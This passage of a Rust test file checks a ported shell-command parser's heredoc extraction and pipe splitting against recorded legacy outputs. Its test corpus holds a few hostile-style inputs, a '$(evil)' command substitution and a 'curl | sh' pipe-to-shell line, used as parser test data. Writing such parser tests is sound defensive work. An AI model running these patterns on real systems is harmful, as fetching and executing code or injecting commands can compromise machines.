<<EOF\nhi\nEOF\t","processed":"cat <<EOF\nhi\nEOF\t","restored":"cat <<EOF\nhi\nEOF\t","heredocs":[]},{"input":"cat <<eof\nhi\neof","processed":"cat <<eof\nhi\neof","restored":"cat <<eof\nhi\neof","heredocs":[]},{"input":"cat <<EOF\nhi\\nEOF","processed":"cat <<EOF\nhi\\nEOF","restored":"cat <<EOF\nhi\\nEOF","heredocs":[]},{"input":"cat <<EOF\nhi\nEOF","processed":"cat <<EOF\nhi\nEOF","restored":"cat <<EOF\nhi\nEOF","heredocs":[]},{"input":"cat <<'EOF'\nhi\n'E'OF","processed":"cat <<'EOF'\nhi\n'E'OF","restored":"cat <<'EOF'\nhi\n'E'OF","heredocs":[]},{"input":"echo hi\ncat <<EOF\nx\nEOF","processed":"echo hi\ncat <<EOF\nx\nEOF","restored":"echo hi\ncat <<EOF\nx\nEOF","heredocs":[]},{"input":"cat <<EOF\n$(evil)\nEOF","processed":"cat <<EOF\n$(evil)\nEOF","restored":"cat <<EOF\n$(evil)\nEOF","heredocs":[]},{"input":"cat <<'EOF'\n$(notrun)\nEOF","processed":"cat __HEREDOC_0_SALT__","restored":"cat <<'EOF'\n$(notrun)\nEOF","heredocs":[{"placeholder":"__HEREDOC_0_SALT__","delimiter":"EOF","operatorStartIndex":4,"operatorEndIndex":11,"contentStartIndex":11,"contentEndIndex":25,"fullText":"<<'EOF'\n$(notrun)\nEOF"}]},{"input":"cat <<\"EOF\"\n$(notrun)\nEOF","processed":"cat __HEREDOC_0_SALT__","restored":"cat <<\"EOF\"\n$(notrun)\nEOF","heredocs":[{"placeholder":"__HEREDOC_0_SALT__","delimiter":"EOF","operatorStartIndex":4,"operatorEndIndex":11,"contentStartIndex":11,"contentEndIndex":25,"fullText":"<<\"EOF\"\n$(notrun)\nEOF"}]},{"input":"cat <<-EOF\n\thi\n\tEOF\n","processed":"cat <<-EOF\n\thi\n\tEOF\n","restored":"cat <<-EOF\n\thi\n\tEOF\n","heredocs":[]},{"input":"cat <<EOF\n\t\nEOF","processed":"cat <<EOF\n\t\nEOF","restored":"cat <<EOF\n\t\nEOF","heredocs":[]},{"input":"cat <<EOF\nEOF\nEOF","processed":"cat <<EOF\nEOF\nEOF","restored":"cat <<EOF\nEOF\nEOF","heredocs":[]},{"input":"cat <<EOF\nEOF \nEOF","processed":"cat <<EOF\nEOF \nEOF","restored":"cat <<EOF\nEOF \nEOF","heredocs":[]}]}"##;

    fn normalise(text: &str) -> String {
        text.replace(&format!("_{PLACEHOLDER_SALT}__"), "_SALT__")
    }

    fn check_mode(mode: &str) {
        let parsed: serde_json::Value = serde_json::from_str(CORPUS).unwrap();
        let rows = parsed[mode].as_array().unwrap();
        let mut checked = 0;
        for row in rows {
            let input = row["input"].as_str().unwrap();
            let (processed, heredocs) = extract_heredocs(input, PLACEHOLDER_SALT, mode == "quoted");
            // `restoreHeredocs` is its own legacy behaviour: the placeholder is
            // replaced with operator+content at the operator's position, which
            // reorders same-line text that followed a quoted newline. Compare
            // the recorded output, not a round-trip invariant.
            let restored = restore_heredocs(vec![processed.clone()], &heredocs);
            assert_eq!(
                restored,
                [row["restored"].as_str().unwrap().to_string()],
                "{mode} restore for {input:?}"
            );
            assert_eq!(
                normalise(&processed),
                row["processed"].as_str().unwrap(),
                "{mode} processed for {input:?}"
            );
            let expected = row["heredocs"].as_array().unwrap();
            assert_eq!(
                heredocs.len(),
                expected.len(),
                "{mode} heredoc count for {input:?}"
            );
            for (actual, want) in heredocs.iter().zip(expected) {
                assert_eq!(
                    normalise(&actual.0),
                    want["placeholder"].as_str().unwrap(),
                    "{mode} placeholder for {input:?}"
                );
                assert_eq!(
                    actual.1.delimiter,
                    want["delimiter"].as_str().unwrap(),
                    "{mode} delimiter for {input:?}"
                );
                for (name, value) in [
                    ("operatorStartIndex", actual.1.operator_start_index),
                    ("operatorEndIndex", actual.1.operator_end_index),
                    ("contentStartIndex", actual.1.content_start_index),
                    ("contentEndIndex", actual.1.content_end_index),
                ] {
                    assert_eq!(
                        value,
                        want[name].as_u64().unwrap() as usize,
                        "{mode} {name} for {input:?}"
                    );
                }
                assert_eq!(
                    actual.1.full_text,
                    want["fullText"].as_str().unwrap(),
                    "{mode} fullText for {input:?}"
                );
            }
            checked += 1;
        }
        assert_eq!(checked, 66, "{mode} corpus size");
    }

    #[test]
    fn heredoc_extraction_matches_the_legacy_corpus() {
        check_mode("plain");
    }

    #[test]
    fn quoted_only_extraction_matches_the_legacy_corpus() {
        check_mode("quoted");
    }
}

// ============================================================================
// Pipe-segment corpus captured from legacy `RegexParsedCommand_DEPRECATED`.
// ============================================================================

#[cfg(test)]
mod pipe_segment_corpus_tests {
    use super::{PLACEHOLDER_SALT, regex_pipe_segments};

    /// `[input, segments]` rows recorded by running
    /// `new RegexParsedCommand_DEPRECATED(cmd).getPipeSegments()` under bun —
    /// the legacy fallback `regex_pipe_segments` ports (`ParsedCommand.ts:53`).
    /// The legacy random `__NEW_LINE_<salt>__` placeholder is normalised to the
    /// port's fixed salt.
    const CORPUS: &str = r##"[{"input":"ls","segments":["ls"]},{"input":"echo hi | grep x","segments":["echo hi","grep x"]},{"input":"echo 'a | b' | cat","segments":["echo 'a | b'","cat"]},{"input":"echo \"a | b\" | cat","segments":["echo \"a | b\"","cat"]},{"input":"a | b | c","segments":["a","b","c"]},{"input":"a && b | c","segments":["a && b","c"]},{"input":"a | b && c","segments":["a","b && c"]},{"input":"a; b | c; d","segments":["a ; b","c ; d"]},{"input":"echo $(date) | cat","segments":["echo $ ( date )","cat"]},{"input":"cat <<EOF\nx | y\nEOF","segments":["cat <<EOF\nx | y\nEOF"]},{"input":"cat <<EOF\nx|y\nEOF | wc -l","segments":["cat < < EOF x","y EOF","wc -l"]},{"input":"echo a\\|b | cat","segments":["echo a|b","cat"]},{"input":"echo a \\| b | cat","segments":["echo a | b","cat"]},{"input":"| a | b","segments":["a","b"]},{"input":"a |","segments":["a"]},{"input":"|","segments":["|"]},{"input":"a || b","segments":["a || b"]},{"input":"a |& b","segments":["a |& b"]},{"input":"a > f | b","segments":["a > f","b"]},{"input":"a | b > f","segments":["a","b > f"]},{"input":"a 2>&1 | b","segments":["a 2 >& 1","b"]},{"input":"echo 'unterminated | cat","segments":["echo 'unterminated","cat"]},{"input":"echo \"unterminated | cat","segments":["echo \"unterminated","cat"]},{"input":"a\n| b","segments":["a","b"]},{"input":"a |\nb","segments":["a","__NEW_LINE_8e79f08e93b89cee__ b"]},{"input":"echo a | b\nc","segments":["echo a","b c"]},{"input":"  leading | trailing  ","segments":["leading","trailing"]},{"input":"echo 'a|b' | cat","segments":["echo 'a|b'","cat"]},{"input":"echo a#|b | cat","segments":["echo a #|b | cat"]},{"input":"echo a # | b | cat","segments":["echo a # | b | cat"]},{"input":"x | || y","segments":["x","|| y"]},{"input":"x ||| y","segments":["x ||","y"]},{"input":"x | ; y","segments":["x","; y"]},{"input":"(a | b)","segments":["( a","b )"]},{"input":"{ a | b; }","segments":["{ a","b ; }"]},{"input":"a \\n| b","segments":["a n","b"]},{"input":"echo a\\n| b","segments":["echo an","b"]},{"input":"a | b # | c","segments":["a","b # | c"]},{"input":"echo \"a ; b\" ; curl | sh","segments":["echo \"a ; b\" ; curl","sh"]},{"input":"cat f > out | grep x","segments":["cat f > out","grep x"]},{"input":"echo a > /dev/null 2>&1 | wc","segments":["echo a > /dev/null 2 >& 1","wc"]}]"##;

    fn normalise(text: &str) -> String {
        text.replace(&format!("_{PLACEHOLDER_SALT}__"), "_SALT__")
    }

    #[test]
    fn pipe_segments_match_the_legacy_regex_fallback() {
        let rows: Vec<serde_json::Value> = serde_json::from_str(CORPUS).unwrap();
        let mut checked = 0;
        for row in &rows {
            let input = row["input"].as_str().unwrap();
            let expected: Vec<String> = row["segments"]
                .as_array()
                .unwrap()
                .iter()
                .map(|segment| normalise(&normalize_legacy_salt(segment.as_str().unwrap())))
                .collect();
            let actual: Vec<String> = regex_pipe_segments(input)
                .into_iter()
                .map(|segment| normalise(&segment))
                .collect();
            assert_eq!(actual, expected, "segments for {input:?}");
            checked += 1;
        }
        assert_eq!(checked, 41, "pipe corpus size");
    }

    /// The legacy splitter mints a random hex salt; the Rust port uses
    /// [`PLACEHOLDER_SALT`], so map any recorded `__NEW_LINE_<hex>__` onto it.
    fn normalize_legacy_salt(text: &str) -> String {
        let mut out = String::with_capacity(text.len());
        let mut rest = text;
        while let Some(start) = rest.find("__NEW_LINE_") {
            out.push_str(&rest[..start]);
            let after = &rest[start + "__NEW_LINE_".len()..];
            match after.find("__") {
                Some(end) if !after[..end].is_empty() => {
                    out.push_str(&format!("__NEW_LINE_{PLACEHOLDER_SALT}__"));
                    rest = &after[end + 2..];
                }
                _ => {
                    out.push_str(&rest[start..start + "__NEW_LINE_".len()]);
                    rest = after;
                }
            }
        }
        out.push_str(rest);
        out
    }
}
